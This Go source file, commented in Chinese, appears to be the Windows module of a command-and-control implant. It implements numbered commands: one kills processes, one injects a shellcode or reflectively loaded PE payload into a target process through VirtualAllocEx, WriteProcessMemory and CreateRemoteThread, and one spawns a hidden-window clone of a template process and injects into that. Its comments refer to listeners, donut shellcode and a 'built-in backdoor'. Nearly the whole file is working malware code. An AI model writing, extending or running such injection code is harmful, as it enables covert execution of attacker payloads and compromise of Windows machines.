//go:build windows

package main

// 本文件是 0xAA / 0xA3 / 0xB4 的 Windows 实现：
//   - 0xAA：OpenProcess(PROCESS_TERMINATE) + TerminateProcess；
//   - 0xB4：OpenProcess → VirtualAllocEx → WriteProcessMemory → CreateRemoteThread；
//   - 0xA3：QueryFullProcessImageName 取模板映像 → CreateProcessW 起隐藏窗口新进程
//     → 对子进程做同样的注入。
//
// 全部使用 Go 1.20 标准库 syscall（无第三方依赖、无 cgo）：syscall 已导出
// OpenProcess / TerminateProcess / CloseHandle / CreateProcess / Toolhelp32 快照；
// VirtualAllocEx / WriteProcessMemory / CreateRemoteThread / QueryFullProcessImageNameW
// 不在 syscall 的导出表里，按 kernel32 的原生入口用 LazyDLL 解析。
//
// 结论性说明：0xA3/0xB4 只在 windows/amd64 上真正可用（x64 shellcode 注入 64 位
// 进程）。32 位 Windows 构建编译通过但不声明/不执行该能力，如实回报不支持。

import (
	"fmt"
	"runtime"
	"syscall"
	"unsafe"
)

// Win32 标志位（syscall 未导出的按 Platform SDK 取值）。
const (
	// 进程访问权限。
	winProcessCreateThread     = 0x0002
	winProcessVMOperation      = 0x0008
	winProcessVMWrite          = 0x0020
	winProcessVMRead           = 0x0010
	winProcessQueryLimitedInfo = 0x1000
	// 内存分配。
	winMemCommit  = 0x00001000
	winMemReserve = 0x00002000
	// 进程创建与 Toolhelp 快照。
	winCreateNewConsole = 0x00000010
	winSnapProcess      = 0x00000002
	// 进程映像路径缓冲上限（含 NUL；Win32 长路径上限）。
	winMaxImagePath = 32768
)

// kernel32 的原生入口：LazyDLL 在首次 Call 时才解析，缺符号会立即暴露。
var (
	kernel32DLL = syscall.NewLazyDLL("kernel32.dll")

	procVirtualAllocEx             = kernel32DLL.NewProc("VirtualAllocEx")
	procWriteProcessMemory         = kernel32DLL.NewProc("WriteProcessMemory")
	procCreateRemoteThread         = kernel32DLL.NewProc("CreateRemoteThread")
	procQueryFullProcessImageNameW = kernel32DLL.NewProc("QueryFullProcessImageNameW")
)

// processInjectSupported 返回本平台能否真正执行 0xA3/0xB4：仅 windows/amd64。
func processInjectSupported() bool {
	return runtime.GOARCH == "amd64"
}

// terminateProcess 终止指定 PID（0xAA）。
//
// TerminateProcess 是异步的：不等目标退出，也不检查退出码；句柄立即关闭。
func terminateProcess(pid int) error {
	h, err := syscall.OpenProcess(syscall.PROCESS_TERMINATE, false, uint32(pid))
	if err != nil {
		return fmt.Errorf("打开进程 %d 失败：%v", pid, err)
	}
	defer syscall.CloseHandle(h)
	if err := syscall.TerminateProcess(h, 1); err != nil {
		return fmt.Errorf("终止进程 %d 失败：%v", pid, err)
	}
	return nil
}

// injectShellcode 按 0xB4 的契约把载荷注入指定 PID 的地址空间。
//
// 载荷有两种形态：
//   - 新版监听器：windows/amd64 PE 映像（hex 解码后的 "MZ" 开头）→ 反射加载
//     （VirtualAllocEx + 修复重定位/导入表 + 从入口点起线程），Windows 7 可用；
//   - 旧版监听器：donut 生成的 PIC shellcode → 直接分配写入并起线程（兼容路径）。
func injectShellcode(pid int, payload []byte) error {
	if isPEPayload(payload) {
		return injectPEPayload(pid, payload)
	}
	h, err := syscall.OpenProcess(
		winProcessCreateThread|syscall.PROCESS_QUERY_INFORMATION|
			winProcessVMOperation|winProcessVMWrite|winProcessVMRead,
		false, uint32(pid))
	if err != nil {
		return fmt.Errorf("打开目标进程 %d 失败：%v", pid, err)
	}
	defer syscall.CloseHandle(h)
	return injectIntoHandle(h, payload)
}

// cloneAndInject 以模板进程的映像创建隐藏窗口新进程，并把载荷注入这个新进程（0xA3）。
//
// PE 载荷走反射加载；旧 donut shellcode 走「起进程 → 分配写入 → 远程线程」的
// 兼容路径。
func cloneAndInject(templatePID int, payload []byte) error {
	if isPEPayload(payload) {
		return cloneAndInjectPE(templatePID, payload)
	}
	imagePath, err := templateImagePath(templatePID)
	if err != nil {
		// 取不到完整路径时回落到 Toolhelp 快照里的映像基名：基名交给
		// CreateProcessW 会走默认搜索顺序，可能解析不到，但比整条克隆直接失败
		// 多一条路（与平台内置后门的取舍一致）。
		name, nameErr := templateImageName(uint32(templatePID))
		if nameErr != nil {
			return fmt.Errorf("获取模板进程映像失败：%v", err)
		}
		imagePath = name
	}
	child, err := spawnHiddenProcess(imagePath)
	if err != nil {
		return fmt.Errorf("创建克隆进程失败：%v", err)
	}
	defer syscall.CloseHandle(child)
	if err := injectIntoHandle(child, payload); err != nil {
		return fmt.Errorf("注入克隆进程失败：%v", err)
	}
	return nil
}

// injectIntoHandle 在已打开的进程句柄内完成分配 → 写入 → 创建远程线程。
func injectIntoHandle(processHandle syscall.Handle, shellcode []byte) error {
	if len(shellcode) == 0 {
		return fmt.Errorf("载荷为空")
	}
	addr, err := virtualAllocEx(processHandle, len(shellcode))
	if err != nil {
		return err
	}
	if err := writeProcessMemory(processHandle, addr, shellcode); err != nil {
		return err
	}
	thread, err := createRemoteThread(processHandle, addr)
	if err != nil {
		return err
	}
	// 线程句柄本进程不再使用；关闭它不影响远程线程继续执行。
	_ = syscall.CloseHandle(thread)
	// 远程内存不回收：远程线程可能尚未取码，释放会踩到已释放页。
	return nil
}

// virtualAllocEx 在目标进程内申请一页 PAGE_EXECUTE_READWRITE 内存。
func virtualAllocEx(processHandle syscall.Handle, size int) (uintptr, error) {
	addr, _, lastErr := procVirtualAllocEx.Call(
		uintptr(processHandle), 0, uintptr(size),
		winMemCommit|winMemReserve, syscall.PAGE_EXECUTE_READWRITE)
	if addr == 0 {
		return 0, fmt.Errorf("在目标进程内分配内存失败：%v", win32Error(lastErr))
	}
	return addr, nil
}

// writeProcessMemory 把载荷写入目标进程的已分配内存。
func writeProcessMemory(processHandle syscall.Handle, addr uintptr, data []byte) error {
	var written uintptr
	ok, _, lastErr := procWriteProcessMemory.Call(
		uintptr(processHandle), addr,
		uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)),
		uintptr(unsafe.Pointer(&written)))
	if ok == 0 {
		return fmt.Errorf("写入目标进程内存失败：%v", win32Error(lastErr))
	}
	if written != uintptr(len(data)) {
		return fmt.Errorf("写入目标进程内存不完整：%d/%d 字节", written, len(data))
	}
	return nil
}

// createRemoteThread 让目标进程从 addr 开始执行载荷。
func createRemoteThread(processHandle syscall.Handle, addr uintptr) (syscall.Handle, error) {
	thread, _, lastErr := procCreateRemoteThread.Call(
		uintptr(processHandle), 0, 0, addr, 0, 0, 0)
	if thread == 0 {
		return 0, fmt.Errorf("创建远程线程失败：%v", win32Error(lastErr))
	}
	return syscall.Handle(thread), nil
}

// templateImagePath 用 QueryFullProcessImageNameW 取模板进程的完整映像路径。
func templateImagePath(pid int) (string, error) {
	h, err := syscall.OpenProcess(winProcessQueryLimitedInfo, false, uint32(pid))
	if err != nil {
		return "", fmt.Errorf("打开模板进程 %d 失败：%v", pid, err)
	}
	defer syscall.CloseHandle(h)

	buf := make([]uint16, 1024)
	for {
		size := uint32(len(buf))
		ret, _, lastErr := procQueryFullProcessImageNameW.Call(
			uintptr(h), 0,
			uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&size)))
		if ret != 0 {
			if size == 0 || int(size) > len(buf) {
				return "", fmt.Errorf("获取模板进程映像路径失败：返回长度非法")
			}
			return syscall.UTF16ToString(buf[:size]), nil
		}
		// ERROR_INSUFFICIENT_BUFFER 时 size 回带所需长度（含结尾 NUL）：按需重试一次。
		if int(size) > len(buf) && int(size) <= winMaxImagePath {
			buf = make([]uint16, size)
			continue
		}
		return "", fmt.Errorf("获取模板进程映像路径失败：%v", win32Error(lastErr))
	}
}

// templateImageName 回落到 Toolhelp32 快照取模板进程的映像基名。
func templateImageName(pid uint32) (string, error) {
	snapshot, err := syscall.CreateToolhelp32Snapshot(winSnapProcess, 0)
	if err != nil {
		return "", fmt.Errorf("创建进程快照失败：%v", err)
	}
	defer syscall.CloseHandle(snapshot)

	var entry syscall.ProcessEntry32
	entry.Size = uint32(unsafe.Sizeof(entry))
	if err := syscall.Process32First(snapshot, &entry); err != nil {
		return "", fmt.Errorf("枚举进程快照失败：%v", err)
	}
	for {
		if entry.ProcessID == pid {
			name := syscall.UTF16ToString(entry.ExeFile[:])
			if name == "" {
				return "", fmt.Errorf("进程 %d 的映像名为空", pid)
			}
			return name, nil
		}
		if err := syscall.Process32Next(snapshot, &entry); err != nil {
			break
		}
	}
	return "", fmt.Errorf("进程快照里找不到 PID %d", pid)
}

// spawnHiddenProcess 以指定映像路径创建一个隐藏窗口的新进程，返回进程句柄。
func spawnHiddenProcess(imagePath string) (syscall.Handle, error) {
	cmdline, err := syscall.UTF16PtrFromString(imagePath)
	if err != nil {
		return 0, fmt.Errorf("映像路径非法：%v", err)
	}
	var si syscall.StartupInfo
	var pi syscall.ProcessInformation
	si.Cb = uint32(unsafe.Sizeof(si))
	si.Flags = syscall.STARTF_USESHOWWINDOW
	si.ShowWindow = syscall.SW_HIDE
	if err := syscall.CreateProcess(nil, cmdline, nil, nil, false,
		winCreateNewConsole, nil, nil, &si, &pi); err != nil {
		return 0, err
	}
	// 主线程句柄本进程不用，立即关闭；进程句柄交给调用方。
	_ = syscall.CloseHandle(pi.Thread)
	return pi.Process, nil
}

// win32Error 把 LazyProc.Call 带回的 LastError 归一成可读错误。
//
// Proc.Call 在成功时也会返回非 nil 的 Errno(0)，因此只在调用失败时使用；
// 失败但错误码为 0 时给一个明确的兜底描述。
func win32Error(lastErr error) error {
	errno, ok := lastErr.(syscall.Errno)
	if !ok {
		if lastErr == nil {
			return fmt.Errorf("未知 Win32 错误")
		}
		return lastErr
	}
	if errno == 0 {
		return fmt.Errorf("Win32 错误码 0（未知失败）")
	}
	return errno
}
